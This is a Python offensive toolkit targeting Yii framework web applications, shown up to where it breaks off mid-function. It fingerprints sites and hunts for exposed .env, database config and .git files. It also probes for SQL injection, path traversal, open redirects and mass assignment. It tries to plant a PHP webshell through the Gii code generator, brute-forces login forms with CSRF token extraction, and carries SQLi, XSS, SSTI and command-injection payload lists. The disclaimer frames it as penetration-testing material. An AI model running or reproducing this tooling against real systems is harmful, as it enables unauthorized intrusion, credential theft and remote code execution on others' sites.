#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════════════╗
║          DCT YII FRAMEWORK RECON & EXPLOIT TOOLKIT                          ║
║          Author  : baba01hacker                                              ║
║          Team    : Doraemon Cyber Team (DCT)                                 ║
║          Purpose : Authorized Penetration Testing / CTF / Red Team           ║
║          License : For educational and authorized use only                   ║
╚══════════════════════════════════════════════════════════════════════════════╝
"""

import argparse
import sys
import os
import re
import json
import time
import base64
import hashlib
import urllib.parse
import http.client
import ssl
import socket
import threading
import random
import string
from urllib.parse import urlparse, urlencode, quote
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed

# ──────────────────────────────────────────────────────────────────────────────
# COLORS & OUTPUT
# ──────────────────────────────────────────────────────────────────────────────

class C:
    RED     = "\033[91m"
    GREEN   = "\033[92m"
    YELLOW  = "\033[93m"
    BLUE    = "\033[94m"
    MAGENTA = "\033[95m"
    CYAN    = "\033[96m"
    WHITE   = "\033[97m"
    BOLD    = "\033[1m"
    DIM     = "\033[2m"
    RESET   = "\033[0m"

def banner():
    print(f"""{C.CYAN}{C.BOLD}
 ██████╗  ██████╗████████╗    ██╗   ██╗██╗██╗    ████████╗ ██████╗  ██████╗ ██╗  ██╗██╗████████╗
 ██╔══██╗██╔════╝╚══██╔══╝    ╚██╗ ██╔╝██║██║    ╚══██╔══╝██╔═══██╗██╔═══██╗██║ ██╔╝██║╚══██╔══╝
 ██║  ██║██║        ██║        ╚████╔╝ ██║██║       ██║   ██║   ██║██║   ██║█████╔╝ ██║   ██║   
 ██║  ██║██║        ██║         ╚██╔╝  ██║██║       ██║   ██║   ██║██║   ██║██╔═██╗ ██║   ██║   
 ██████╔╝╚██████╗   ██║          ██║   ██║██║       ██║   ╚██████╔╝╚██████╔╝██║  ██╗██║   ██║   
 ╚═════╝  ╚═════╝   ╚═╝          ╚═╝   ╚═╝╚═╝       ╚═╝    ╚═════╝  ╚═════╝ ╚═╝  ╚═╝╚═╝   ╚═╝  
{C.RESET}
{C.MAGENTA}                         Yii Framework Recon & Exploit Toolkit{C.RESET}
{C.DIM}                         baba01hacker | Doraemon Cyber Team (DCT){C.RESET}
{C.YELLOW}  ┌─────────────────────────────────────────────────────────────────┐
  │  For authorized penetration testing, CTF, and red team use only │
  └─────────────────────────────────────────────────────────────────┘{C.RESET}
""")

def info(msg):    print(f"  {C.CYAN}[*]{C.RESET} {msg}")
def success(msg): print(f"  {C.GREEN}[+]{C.RESET} {msg}")
def warn(msg):    print(f"  {C.YELLOW}[!]{C.RESET} {msg}")
def error(msg):   print(f"  {C.RED}[-]{C.RESET} {msg}")
def found(msg):   print(f"  {C.GREEN}{C.BOLD}[FOUND]{C.RESET} {msg}")
def vuln(msg):    print(f"  {C.RED}{C.BOLD}[VULN]{C.RESET}  {msg}")
def section(msg): print(f"\n{C.BLUE}{C.BOLD}{'═'*60}\n  {msg}\n{'═'*60}{C.RESET}")

# ──────────────────────────────────────────────────────────────────────────────
# HTTP CLIENT (no external deps)
# ──────────────────────────────────────────────────────────────────────────────

DEFAULT_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
DEFAULT_TIMEOUT = 15

class HttpResponse:
    def __init__(self, status, headers, body, url):
        self.status  = status
        self.headers = headers
        self.body    = body
        self.url     = url
        self.text    = body.decode("utf-8", errors="replace") if isinstance(body, bytes) else body

class HttpClient:
    def __init__(self, proxy=None, timeout=DEFAULT_TIMEOUT, verify_ssl=False,
                 user_agent=DEFAULT_UA, cookies=None, headers=None):
        self.proxy      = proxy
        self.timeout    = timeout
        self.verify_ssl = verify_ssl
        self.ua         = user_agent
        self.cookies    = cookies or {}
        self.extra_hdrs = headers or {}
        self.session_cookies = {}

    def _parse_url(self, url):
        p = urlparse(url)
        scheme = p.scheme or "http"
        host   = p.netloc
        path   = p.path or "/"
        if p.query:
            path += "?" + p.query
        port = p.port or (443 if scheme == "https" else 80)
        return scheme, host.split(":")[0], port, path

    def _build_cookie_header(self):
        merged = {**self.session_cookies, **self.cookies}
        return "; ".join(f"{k}={v}" for k, v in merged.items()) if merged else None

    def _store_cookies(self, response_headers):
        for key, val in response_headers.items():
            if key.lower() == "set-cookie":
                parts = val.split(";")[0].strip()
                if "=" in parts:
                    k, v = parts.split("=", 1)
                    self.session_cookies[k.strip()] = v.strip()

    def request(self, method, url, data=None, headers=None, follow_redirects=True, max_redirects=5):
        scheme, host, port, path = self._parse_url(url)
        req_headers = {
            "Host": host if port in (80, 443) else f"{host}:{port}",
            "User-Agent": self.ua,
            "Accept": "*/*",
            "Connection": "close",
        }
        cookie_hdr = self._build_cookie_header()
        if cookie_hdr:
            req_headers["Cookie"] = cookie_hdr
        if headers:
            req_headers.update(headers)
        if self.extra_hdrs:
            req_headers.update(self.extra_hdrs)

        body_bytes = None
        if data:
            if isinstance(data, dict):
                body_bytes = urlencode(data).encode()
                req_headers["Content-Type"] = "application/x-www-form-urlencoded"
            elif isinstance(data, str):
                body_bytes = data.encode()
            elif isinstance(data, bytes):
                body_bytes = data
            req_headers["Content-Length"] = str(len(body_bytes))

        ctx = ssl.create_default_context()
        if not self.verify_ssl:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE

        try:
            if scheme == "https":
                conn = http.client.HTTPSConnection(host, port, timeout=self.timeout, context=ctx)
            else:
                conn = http.client.HTTPConnection(host, port, timeout=self.timeout)

            conn.request(method, path, body=body_bytes, headers=req_headers)
            resp = conn.getresponse()
            body = resp.read()
            resp_hdrs = dict(resp.getheaders())
            self._store_cookies(resp_hdrs)

            if follow_redirects and resp.status in (301, 302, 303, 307, 308) and max_redirects > 0:
                location = resp.getheader("Location")
                if location:
                    if not location.startswith("http"):
                        location = f"{scheme}://{host}:{port}{location}"
                    return self.request("GET", location, headers=headers,
                                        follow_redirects=True, max_redirects=max_redirects-1)

            return HttpResponse(resp.status, resp_hdrs, body, url)
        except Exception as e:
            return None

    def get(self, url, **kwargs):
        return self.request("GET", url, **kwargs)

    def post(self, url, data=None, **kwargs):
        return self.request("POST", url, data=data, **kwargs)

# ──────────────────────────────────────────────────────────────────────────────
# FINGERPRINTING MODULE
# ──────────────────────────────────────────────────────────────────────────────

class YiiFingerprinter:
    """Detect Yii 1.x and 2.x installations, version, and configuration."""

    YII1_INDICATORS = [
        "/index.php?r=site/index",
        "/protected/runtime/",
        "/framework/yii.php",
        "/framework/YiiBase.php",
        "/protected/config/main.php",
    ]

    YII2_INDICATORS = [
        "/vendor/yiisoft/yii2/Yii.php",
        "/web/index.php",
        "/backend/web/index.php",
        "/frontend/web/index.php",
        "/runtime/",
        "/vendor/",
        "/_protected/",
    ]

    YII_HEADERS = ["x-powered-by", "x-yii-version"]

    YII1_PATTERNS = [
        r"Yii Framework/1\.\d+",
        r"yii\.js",
        r"CWebApplication",
        r"protected/runtime",
        r"Yii::app\(\)",
    ]

    YII2_PATTERNS = [
        r"Yii Framework/2\.\d+",
        r"yii2",
        r"yii\.js",
        r"yii/web/Application",
        r"vendor/yiisoft",
    ]

    ERROR_PATTERNS = {
        "yii1": [
            r"CHttpException",
            r"CWebApplication",
            r"Yii::app\(\)->",
            r"yii-1\.\d",
            r"<b>Yii Application</b>",
        ],
        "yii2": [
            r"yii\\web\\HttpException",
            r"yii\\base\\",
            r"Yii 2\.0",
            r"yii2",
            r"Yii::t\(",
        ]
    }

    def __init__(self, client: HttpClient, target: str):
        self.client = client
        self.target = target.rstrip("/")
        self.result = {
            "is_yii": False,
            "version": "unknown",
            "framework_version": None,
            "debug_mode": False,
            "gii_enabled": False,
            "error_details": False,
            "paths_found": [],
            "headers": {},
        }

    def run(self):
        section("FINGERPRINTING")
        self._check_headers()
        self._check_paths()
        self._check_error_pages()
        self._check_gii()
        self._check_debug()
        self._report()
        return self.result

    def _check_headers(self):
        info("Checking HTTP headers...")
        resp = self.client.get(self.target)
        if not resp:
            return
        for h in self.YII_HEADERS:
            for k, v in resp.headers.items():
                if k.lower() == h:
                    self.result["headers"][h] = v
                    found(f"Header: {k}: {v}")
                    self.result["is_yii"] = True
                    if "1." in v:
                        self.result["version"] = "yii1"
                        self.result["framework_version"] = v
                    elif "2." in v:
                        self.result["version"] = "yii2"
                        self.result["framework_version"] = v

        # Body patterns
        if resp.text:
            for pat in self.YII1_PATTERNS:
                if re.search(pat, resp.text, re.I):
                    self.result["is_yii"] = True
                    self.result["version"] = "yii1"
                    found(f"Yii 1.x pattern in body: {pat}")
                    break
            for pat in self.YII2_PATTERNS:
                if re.search(pat, resp.text, re.I):
                    self.result["is_yii"] = True
                    self.result["version"] = "yii2"
                    found(f"Yii 2.x pattern in body: {pat}")
                    break

    def _check_paths(self):
        info("Probing framework paths...")
        all_paths = self.YII1_INDICATORS + self.YII2_INDICATORS
        for path in all_paths:
            url = self.target + path
            resp = self.client.get(url)
            if resp and resp.status not in (404, 410):
                found(f"[{resp.status}] {url}")
                self.result["paths_found"].append({"url": url, "status": resp.status})
                self.result["is_yii"] = True

    def _check_error_pages(self):
        info("Triggering error pages for framework leak...")
        error_urls = [
            self.target + "/index.php?r=NONEXISTENT_ROUTE_DCT",
            self.target + "/index.php?r=site/nonexistent",
            self.target + "/<>",
            self.target + "/web/index.php?r=NONEXISTENT",
        ]
        for url in error_urls:
            resp = self.client.get(url)
            if not resp:
                continue
            text = resp.text
            for ver, patterns in self.ERROR_PATTERNS.items():
                for pat in patterns:
                    if re.search(pat, text, re.I):
                        found(f"Error leak → {ver} detected via: {pat}")
                        self.result["is_yii"] = True
                        self.result["version"] = ver
                        self.result["error_details"] = True
                        # Try extract version
                        vm = re.search(r"(\d+\.\d+\.\d+)", text)
                        if vm:
                            self.result["framework_version"] = vm.group(1)
                        break

    def _check_gii(self):
        info("Checking for Gii code generator...")
        gii_paths = [
            "/gii",
            "/index.php?r=gii",
            "/web/index.php?r=gii",
            "/index.php/gii",
            "/gii/default/login",
            "/backend/web/index.php?r=gii",
        ]
        for path in gii_paths:
            resp = self.client.get(self.target + path)
            if resp and resp.status in (200, 302, 401, 403):
                if resp.status == 200 and ("gii" in resp.text.lower() or "code generator" in resp.text.lower()):
                    vuln(f"GII CODE GENERATOR EXPOSED! → {self.target + path}")
                    self.result["gii_enabled"] = True
                else:
                    found(f"Gii path responded [{resp.status}]: {self.target + path}")

    def _check_debug(self):
        info("Checking debug mode indicators...")
        resp = self.client.get(self.target + "/index.php?r=debug")
        if resp and resp.status == 200 and "debug" in resp.text.lower():
            vuln(f"Debug toolbar may be exposed!")
            self.result["debug_mode"] = True

        debug_paths = ["/debug", "/web/debug", "/index.php/debug"]
        for p in debug_paths:
            r = self.client.get(self.target + p)
            if r and r.status == 200 and ("yii" in r.text.lower() or "debug" in r.text.lower()):
                vuln(f"Debug endpoint exposed: {self.target + p}")
                self.result["debug_mode"] = True

    def _report(self):
        section("FINGERPRINT RESULTS")
        if self.result["is_yii"]:
            success(f"Yii Framework CONFIRMED")
            info(f"  Version    : {self.result['version']}")
            info(f"  FW Version : {self.result['framework_version'] or 'Unknown'}")
            info(f"  Debug Mode : {self.result['debug_mode']}")
            info(f"  Gii Exposed: {self.result['gii_enabled']}")
            info(f"  Error Leak : {self.result['error_details']}")
            info(f"  Paths Found: {len(self.result['paths_found'])}")
        else:
            warn("Yii not confirmed from basic checks — try deeper scan")

# ──────────────────────────────────────────────────────────────────────────────
# DIRECTORY & ENDPOINT DISCOVERY
# ──────────────────────────────────────────────────────────────────────────────

class YiiReconScanner:
    """Enumerate Yii-specific routes, admin panels, config leaks."""

    YII1_ROUTES = [
        "site/index", "site/login", "site/logout", "site/contact", "site/about",
        "site/error", "user/login", "user/register", "user/profile", "user/admin",
        "admin/index", "admin/user", "admin/site", "admin/default/index",
        "backend/site/index", "member/index", "api/index", "api/v1/index",
    ]

    YII2_ROUTES = [
        "site/index", "site/login", "site/logout", "site/signup", "site/contact",
        "user/default/index", "user/default/login", "user/default/register",
        "admin/default/index", "backend/site/index", "backend/user/index",
        "api/index", "api/v1", "api/v2", "gii/default/index",
        "debug/default/index", "debug/default/toolbar",
    ]

    SENSITIVE_FILES = [
        "/.env", "/.env.local", "/.env.production", "/config/.env",
        "/protected/config/db.php", "/protected/config/main.php",
        "/protected/config/params.php", "/protected/config/console.php",
        "/config/db.php", "/config/web.php", "/config/main.php",
        "/config/params.php", "/config/params-local.php",
        "/environments/prod/common/config/main-local.php",
        "/environments/dev/common/config/main-local.php",
        "/web.config", "/phpinfo.php", "/.git/config",
        "/.git/HEAD", "/composer.json", "/composer.lock",
        "/package.json", "/yarn.lock", "/runtime/logs/app.log",
        "/runtime/logs/", "/protected/runtime/application.log",
        "/app/config/web.php",
    ]

    ADMIN_PATHS = [
        "/admin", "/backend", "/admin/login", "/backend/web",
        "/cms", "/manage", "/manager", "/cpanel", "/control",
        "/administrator", "/adminpanel", "/moderator",
    ]

    def __init__(self, client: HttpClient, target: str, version: str = "yii2", threads: int = 10):
        self.client  = client
        self.target  = target.rstrip("/")
        self.version = version
        self.threads = threads
        self.found_routes  = []
        self.found_files   = []
        self.found_admin   = []

    def run(self):
        section("RECON / DISCOVERY")
        self._scan_routes()
        self._scan_sensitive_files()
        self._scan_admin_panels()
        self._report()
        return {
            "routes": self.found_routes,
            "files":  self.found_files,
            "admin":  self.found_admin,
        }

    def _probe(self, url):
        resp = self.client.get(url, follow_redirects=False)
        return resp

    def _scan_routes(self):
        info("Scanning Yii routes...")
        routes = self.YII1_ROUTES if self.version == "yii1" else self.YII2_ROUTES
        base_patterns = [
            "{target}/index.php?r={route}",
            "{target}/index.php/{route}",
            "{target}/web/index.php?r={route}",
            "{target}/{route}",
        ]

        urls_to_check = []
        for route in routes:
            for pat in base_patterns[:2]:  # keep manageable
                urls_to_check.append(pat.format(target=self.target, route=route))

        with ThreadPoolExecutor(max_workers=self.threads) as ex:
            futures = {ex.submit(self._probe, url): url for url in urls_to_check}
            for fut in as_completed(futures):
                url  = futures[fut]
                resp = fut.result()
                if resp and resp.status not in (404, 410):
                    found(f"[{resp.status}] {url}")
                    self.found_routes.append({"url": url, "status": resp.status})

    def _scan_sensitive_files(self):
        info("Scanning sensitive file paths...")
        with ThreadPoolExecutor(max_workers=self.threads) as ex:
            futures = {ex.submit(self._probe, self.target + p): p for p in self.SENSITIVE_FILES}
            for fut in as_completed(futures):
                path = futures[fut]
                resp = fut.result()
                if resp and resp.status not in (404, 410):
                    snippet = resp.text[:120].replace("\n", " ") if resp.text else ""
                    if resp.status == 200:
                        vuln(f"EXPOSED FILE [{resp.status}]: {self.target + path}")
                        vuln(f"  Preview: {snippet}")
                    else:
                        found(f"[{resp.status}] {self.target + path}")
                    self.found_files.append({
                        "path": path,
                        "status": resp.status,
                        "preview": snippet,
                    })

    def _scan_admin_panels(self):
        info("Scanning admin/backend panels...")
        with ThreadPoolExecutor(max_workers=self.threads) as ex:
            futures = {ex.submit(self._probe, self.target + p): p for p in self.ADMIN_PATHS}
            for fut in as_completed(futures):
                path = futures[fut]
                resp = fut.result()
                if resp and resp.status not in (404, 410):
                    found(f"[{resp.status}] Admin panel: {self.target + path}")
                    self.found_admin.append({"path": path, "status": resp.status})

    def _report(self):
        section("DISCOVERY RESULTS")
        info(f"Routes found   : {len(self.found_routes)}")
        info(f"Sensitive files: {len(self.found_files)}")
        info(f"Admin panels   : {len(self.found_admin)}")

# ──────────────────────────────────────────────────────────────────────────────
# CVE & VULNERABILITY MODULES
# ──────────────────────────────────────────────────────────────────────────────

class YiiVulnScanner:
    """Check for known Yii CVEs and common misconfigurations."""

    def __init__(self, client: HttpClient, target: str, version: str = "yii2"):
        self.client  = client
        self.target  = target.rstrip("/")
        self.version = version
        self.vulns   = []

    def run(self):
        section("VULNERABILITY SCANNING")
        self._check_debug_toolbar_leak()
        self._check_gii_unauth()
        self._check_csrf_bypass()
        self._check_open_redirect()
        self._check_mass_assignment()
        self._check_sqli_basic()
        self._check_path_traversal()
        self._check_log_disclosure()
        self._check_phpinfo_leak()
        if self.version == "yii2":
            self._check_cve_2024_4990()
        self._report()
        return self.vulns

    def _add_vuln(self, name, severity, detail, url=""):
        self.vulns.append({
            "name": name, "severity": severity,
            "detail": detail, "url": url
        })
        vuln(f"[{severity}] {name}: {detail}")

    def _check_debug_toolbar_leak(self):
        info("CVE / Debug Toolbar information disclosure...")
        paths = [
            "/debug/default/toolbar",
            "/index.php?r=debug/default/toolbar",
            "/web/index.php?r=debug/default/toolbar",
        ]
        for p in paths:
            resp = self.client.get(self.target + p)
            if resp and resp.status == 200 and ("yii" in resp.text.lower() or "debug" in resp.text.lower()):
                self._add_vuln(
                    "Debug Toolbar Exposed",
                    "HIGH",
                    "Yii2 debug toolbar accessible without authentication — leaks request data, SQL queries, config",
                    self.target + p
                )
                return

    def _check_gii_unauth(self):
        info("Checking Gii code generator (unauthorized access)...")
        gii_endpoints = [
            "/gii", "/index.php?r=gii", "/web/index.php?r=gii",
            "/gii/default/login", "/index.php/gii",
        ]
        for p in gii_endpoints:
            resp = self.client.get(self.target + p)
            if resp and resp.status == 200:
                if "gii" in resp.text.lower() or "generator" in resp.text.lower():
                    self._add_vuln(
                        "Gii Code Generator Exposed",
                        "CRITICAL",
                        "Gii is publicly accessible — attacker can generate arbitrary code/models/controllers",
                        self.target + p
                    )
                    return

    def _check_csrf_bypass(self):
        info("Testing CSRF protection weaknesses...")
        login_paths = ["/site/login", "/index.php?r=site/login", "/user/login"]
        for p in login_paths:
            resp = self.client.get(self.target + p)
            if not resp or resp.status != 200:
                continue
            # Check if CSRF token present in form
            if "_csrf" not in resp.text and "csrf" not in resp.text.lower():
                self._add_vuln(
                    "CSRF Token Missing",
                    "MEDIUM",
                    f"Login/form endpoint does not appear to include CSRF token",
                    self.target + p
                )

    def _check_open_redirect(self):
        info("Testing open redirect in returnUrl/redirectUrl...")
        payloads = [
            "https://evil.com",
            "//evil.com",
            "/\\evil.com",
            "%2F%2Fevil.com",
        ]
        params = ["returnUrl", "redirectUrl", "redirect", "next", "url", "r"]
        for param in params[:2]:
            for payload in payloads[:2]:
                url = f"{self.target}/index.php?r=site/login&{param}={quote(payload)}"
                resp = self.client.get(url, follow_redirects=False)
                if resp and resp.status in (301, 302):
                    loc = resp.headers.get("Location", "")
                    if "evil.com" in loc or payload in loc:
                        self._add_vuln(
                            "Open Redirect",
                            "MEDIUM",
                            f"Parameter '{param}' allows redirect to external URL",
                            url
                        )
                        return

    def _check_mass_assignment(self):
        info("Testing mass assignment / attribute injection...")
        # Try setting role/isAdmin via registration or profile update forms
        test_payloads = [
            {"username": "test_dct", "password": "Test1234!", "role": "admin", "isAdmin": "1"},
            {"User[username]": "test_dct", "User[role]": "admin", "User[isAdmin]": "1"},
        ]
        register_paths = [
            "/site/signup", "/site/register", "/user/register",
            "/index.php?r=site/signup", "/index.php?r=user/register",
        ]
        for p in register_paths:
            url = self.target + p
            resp = self.client.get(url)
            if not resp or resp.status != 200:
                continue
            for payload in test_payloads:
                r2 = self.client.post(url, data=payload)
                if r2 and r2.status in (200, 302):
                    # Heuristic: if success without rejection
                    if "error" not in r2.text.lower() and "invalid" not in r2.text.lower():
                        self._add_vuln(
                            "Potential Mass Assignment",
                            "HIGH",
                            f"Registration endpoint may accept extra attributes (role, isAdmin)",
                            url
                        )
                        break

    def _check_sqli_basic(self):
        info("Testing basic SQL injection on common params...")
        sqli_payloads = ["'", "''", "1' OR '1'='1", "1 AND 1=1--", "1;--"]
        test_params = [
            "/index.php?r=site/index&id=",
            "/index.php?r=user/view&id=",
            "/index.php?r=post/view&id=",
            "/web/index.php?id=",
        ]
        error_sigs = [
            "SQL syntax", "mysql_fetch", "ORA-", "syntax error",
            "SQLSTATE", "PDOException", "CDbException", "yii\\db\\Exception",
            "Integrity constraint", "Column not found",
        ]
        for base_path in test_params:
            for payload in sqli_payloads[:2]:
                url = self.target + base_path + quote(payload)
                resp = self.client.get(url)
                if not resp:
                    continue
                for sig in error_sigs:
                    if sig.lower() in resp.text.lower():
                        self._add_vuln(
                            "SQL Injection (Error-Based)",
                            "CRITICAL",
                            f"SQL error signature '{sig}' triggered with payload: {payload}",
                            url
                        )
                        return

    def _check_path_traversal(self):
        info("Testing path traversal in file/view parameters...")
        traversal_payloads = [
            "../../../../etc/passwd",
            "..%2F..%2F..%2F..%2Fetc%2Fpasswd",
            "....//....//....//etc/passwd",
        ]
        params = ["file", "view", "template", "page", "path", "include"]
        for param in params[:3]:
            for payload in traversal_payloads[:2]:
                url = f"{self.target}/index.php?r=site/index&{param}={quote(payload)}"
                resp = self.client.get(url)
                if resp and ("root:x:" in resp.text or "bin:x:" in resp.text):
                    self._add_vuln(
                        "Path Traversal / LFI",
                        "CRITICAL",
                        f"Parameter '{param}' is vulnerable to path traversal — /etc/passwd exposed",
                        url
                    )
                    return

    def _check_log_disclosure(self):
        info("Checking runtime log exposure...")
        log_paths = [
            "/runtime/logs/app.log",
            "/runtime/logs/",
            "/protected/runtime/application.log",
            "/app/runtime/logs/app.log",
        ]
        for p in log_paths:
            resp = self.client.get(self.target + p)
            if resp and resp.status == 200 and len(resp.text) > 50:
                self._add_vuln(
                    "Runtime Log Disclosure",
                    "HIGH",
                    f"Application log file is publicly readable — may contain stack traces, DB credentials",
                    self.target + p
                )

    def _check_phpinfo_leak(self):
        info("Checking phpinfo / diagnostic page exposure...")
        paths = ["/phpinfo.php", "/info.php", "/test.php", "/php_info.php"]
        for p in paths:
            resp = self.client.get(self.target + p)
            if resp and resp.status == 200 and "phpinfo()" in resp.text:
                self._add_vuln(
                    "phpinfo() Exposed",
                    "MEDIUM",
                    "phpinfo() output publicly accessible — leaks PHP config, server paths, extensions",
                    self.target + p
                )

    def _check_cve_2024_4990(self):
        """
        CVE-2024-4990 — Yii2 deserialization via __wakeup gadget chain in certain versions.
        Probe-only: check for exposed deserialize endpoints.
        """
        info("Probing CVE-2024-4990 (Yii2 deserialization gadget chain)...")
        targets = [
            "/index.php?r=site/index",
            "/web/index.php",
        ]
        # Serialized PHP object probe (canary)
        probe = base64.b64encode(b'O:8:"stdClass":0:{}').decode()
        for t in targets:
            for param in ["data", "payload", "obj", "token", "session"]:
                url = f"{self.target}{t}&{param}={probe}"
                resp = self.client.get(url)
                if resp and ("__wakeup" in resp.text or "unserialize" in resp.text):
                    self._add_vuln(
                        "Potential CVE-2024-4990 (Deserialization)",
                        "CRITICAL",
                        "Endpoint appears to call unserialize() on user-supplied data",
                        url
                    )
                    return

    def _report(self):
        section("VULNERABILITY RESULTS")
        if not self.vulns:
            info("No clear vulnerabilities found in automated scan (manual testing recommended)")
            return
        for v in self.vulns:
            print(f"  {C.RED}[{v['severity']}]{C.RESET} {C.BOLD}{v['name']}{C.RESET}")
            print(f"         {v['detail']}")
            if v['url']:
                print(f"         URL: {C.CYAN}{v['url']}{C.RESET}")
            print()

# ──────────────────────────────────────────────────────────────────────────────
# GII EXPLOIT MODULE
# ──────────────────────────────────────────────────────────────────────────────

class GiiExploiter:
    """Exploit Gii code generator to achieve RCE via webshell generation."""

    def __init__(self, client: HttpClient, target: str):
        self.client = client
        self.target = target.rstrip("/")

    def run(self, shell_path: str = "dct_shell.php"):
        section("GII EXPLOITATION")
        info("Attempting to generate webshell via Gii...")

        gii_base_urls = [
            f"{self.target}/index.php?r=gii/code/preview",
            f"{self.target}/gii/code/preview",
            f"{self.target}/web/index.php?r=gii/code/preview",
        ]

        # Gii generates code files via model/controller generator
        # We target the controller generator to inject PHP code
        webshell_code = '<?php system($_GET["cmd"]); ?>'
        shell_b64 = base64.b64encode(webshell_code.encode()).decode()

        # Standard Gii controller generator payload
        payload = {
            "ControllerGenerator[controller]": f"site/{shell_path.replace('.php','')}",
            "ControllerGenerator[baseClass]": "yii\\web\\Controller",
            "ControllerGenerator[ns]": "app\\controllers",
            "ControllerGenerator[template]": "default",
            "preview": "",
        }

        gii_controller_urls = [
            f"{self.target}/index.php?r=gii/controller",
            f"{self.target}/gii/controller",
            f"{self.target}/web/index.php?r=gii/controller",
        ]

        found_gii = None
        for url in gii_controller_urls:
            resp = self.client.get(url)
            if resp and resp.status == 200 and "controller" in resp.text.lower():
                found_gii = url
                success(f"Gii controller endpoint: {url}")
                break

        if not found_gii:
            error("Gii controller generator not accessible")
            return False

        # Attempt code generation
        info("Submitting controller generator form...")
        resp = self.client.post(found_gii, data=payload)
        if resp and resp.status == 200:
            if "success" in resp.text.lower() or "generated" in resp.text.lower():
                success("Gii code generation succeeded!")
            else:
                warn("Gii response received — check manually for partial success")
            info(f"Try: {self.target}/{shell_path}?cmd=id")
        else:
            error("Gii exploitation attempt failed or requires CSRF token")
            info("Manual step: browse to Gii and generate a controller with embedded PHP")
        return True

# ──────────────────────────────────────────────────────────────────────────────
# CSRF TOKEN EXTRACTION & FORM BRUTEFORCE
# ──────────────────────────────────────────────────────────────────────────────

class YiiAuthBruteforcer:
    """Extract CSRF tokens and bruteforce Yii login forms."""

    def __init__(self, client: HttpClient, target: str, version: str = "yii2"):
        self.client  = client
        self.target  = target.rstrip("/")
        self.version = version

    def _get_login_url(self):
        candidates = [
            "/index.php?r=site/login",
            "/site/login",
            "/user/login",
            "/admin/site/login",
            "/web/index.php?r=site/login",
        ]
        for c in candidates:
            resp = self.client.get(self.target + c)
            if resp and resp.status == 200 and ("password" in resp.text.lower()):
                return self.target + c
        return None

    def _extract_csrf(self, page_text: str):
        patterns = [
            r'name="_csrf(?:-frontend|-backend)?" value="([^"]+)"',
            r'"_csrf"\s*:\s*"([^"]+)"',
            r'csrf-token" content="([^"]+)"',
            r'<meta name="csrf-token" content="([^"]+)"',
        ]
        for pat in patterns:
            m = re.search(pat, page_text)
            if m:
                return m.group(1)
        return None

    def _extract_form_fields(self, page_text: str):
        """Extract all hidden input fields from login form."""
        fields = {}
        for m in re.finditer(r'<input[^>]+type=["\']hidden["\'][^>]*>', page_text, re.I):
            inp = m.group(0)
            nm = re.search(r'name=["\']([^"\']+)["\']', inp)
            vl = re.search(r'value=["\']([^"\']*)["\']', inp)
            if nm:
                fields[nm.group(1)] = vl.group(1) if vl else ""
        return fields

    def bruteforce(self, usernames: list, passwords: list, delay: float = 0.5):
        section("BRUTEFORCE LOGIN")
        login_url = self._get_login_url()
        if not login_url:
            error("Could not find login page")
            return

        info(f"Login URL: {login_url}")
        info(f"Trying {len(usernames)} users × {len(passwords)} passwords...")

        # Detect field names
        resp = self.client.get(login_url)
        if not resp:
            return

        hidden_fields = self._extract_form_fields(resp.text)
        csrf = self._extract_csrf(resp.text)
        if csrf:
            hidden_fields["_csrf"] = csrf
            info(f"CSRF token extracted: {csrf[:20]}...")

        # Detect username/password field names
        user_field = "LoginForm[username]"
        pass_field = "LoginForm[password]"
        if self.version == "yii1":
            user_field = "LoginForm[username]"
            pass_field = "LoginForm[password]"

        for username in usernames:
            for password in passwords:
                # Refresh CSRF per attempt
                r_fresh = self.client.get(login_url)
                if r_fresh:
                    csrf = self._extract_csrf(r_fresh.text)
                    hf   = self._extract_form_fields(r_fresh.text)
                    if csrf:
                        hf["_csrf"] = csrf
                else:
                    hf = hidden_fields.copy()

                payload = {
                    user_field: username,
                    pass_field: password,
                    **hf,
                }

                r = self.client.post(login_url, data=payload, follow_redirects=False)
                if r:
                    # Success heuristics: redirect away from login, or no login form in body
                    if r.status in (301, 302):
                        loc = r.headers.get("Location", "")
                        if "login" not in loc.lower():
                            success(f"CREDENTIALS FOUND! → {username}:{password}")
                            info(f"  Redirect → {loc}")
                            return {"username": username, "password": password}
                    elif r.status == 200:
                        if "logout" in r.text.lower() or "dashboard" in r.text.lower():
                            success(f"LOGIN SUCCESS! → {username}:{password}")
                            return {"username": username, "password": password}

                info(f"  Tried: {username}:{password} → [{r.status if r else 'ERR'}]")
                time.sleep(delay)

        warn("No valid credentials found")
        return None

# ──────────────────────────────────────────────────────────────────────────────
# PARAMETER & INJECTION TESTER
# ──────────────────────────────────────────────────────────────────────────────

class YiiInjectionTester:
    """Deep injection testing: SQLi, XSS, SSTI, command injection on crawled params."""

    SQLI_PAYLOADS = [
        "'",
        "' OR '1'='1",
        "' OR 1=1--",
        "\" OR \"1\"=\"1",
        "1' AND SLEEP(3)--",
        "1 AND 1=2 UNION SELECT NULL--",
        "'; WAITFOR DELAY '0:0:3'--",
    ]

    XSS_PAYLOADS = [
        "<script>alert(1)</script>",
        '"><script>alert(1)</script>',
        "javascript:alert(1)",
        "<img src=x onerror=alert(1)>",
        "';alert(1)//",
    ]

    SSTI_PAYLOADS = [
        "{{7*7}}",
        "${7*7}",
        "<%=7*7%>",
        "{{config}}",
        "{{''.__class__.__mro__}}",
    ]

    CMD_PAYLOADS = [
        ";id",
        "|id",
        "&&id",
        "`id`",
        "$(id)",
        ";sleep 3",
        "| sleep 3",
    ]

    def __init__(self, client: HttpClient, target: str):
        self.client = client
        self.target = target.rstrip("/")
        self.results = []

    def test_url(self, url: str):
        """Test all parameters in a given URL."""
        section(f"INJECTION TESTING: {url}")
        parsed = urlparse(url)
        params = dict(urllib.parse.parse_qsl(parsed.query))

        if not params:
            warn("No query parameters found in URL")
            return

        for param, orig_val in params.items():
            info(f"Testing parameter: {param}")
            self._test_sqli(url, params, param)
            self._test_xss(url, params, param)
            self._test_ssti(url, params, param)
            self._test_cmdi(url, params, param)

        self._report()

    def _build_url(self, base_url: str, params: dict) -> str:
        parsed = urlparse(base_url)
        new_q  = urlencode(params)
        return parsed._replace(query=new_q).geturl()

    def _test_sqli(self, base_url, params, target_param):
        error_sigs = [
            "sql syntax", "mysql_fetch", "ORA-", "syntax error",
            "PDOException", "CDbException", "yii\\db", "SQLSTATE",
            "Integrity constraint", "Column not found",
        ]
        for payload in self.SQLI_PAYLOADS:
            p = {**params, target_param: payload}
            url = self._build_url(base_url, p)
